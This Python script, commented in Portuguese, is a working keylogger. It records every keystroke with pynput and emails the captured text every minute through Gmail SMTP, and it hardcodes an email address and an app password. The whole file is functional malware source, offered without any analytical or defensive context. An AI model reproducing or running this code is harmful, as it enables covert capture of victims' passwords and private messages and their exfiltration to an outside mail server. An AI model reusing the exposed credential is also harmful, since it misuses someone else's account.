from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# CONFIGURAÇÃO DE E-MAIL
EMAIL_ORIGEM = "letapete2@gmail.com"
EMAIL_DESTINO = "letapete2@gmail.com"
SENHA_EMAIL = "mgvc tiik ypet agmb"  # senha de app do Gmail


def enviar_email():
    global log
    if log:
        # Cria a mensagem a partir do log atual
        msg = MIMEText(log, _subtype="plain", _charset="utf-8")
        msg["Subject"] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            # usar contexto para garantir fechamento do socket
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar e-mail: {e}")
        # limpa o buffer de log somente após tentativa de envio
        log = ""

    # Agendar o próximo envio de e-mail em 1 minuto
    Timer(60, enviar_email).start()


def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass  # Ignorar outras teclas especiais


# Inicia o keylogger e o envio automático de e-mails

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Inicia o envio automático de e-mails
    listener.join()
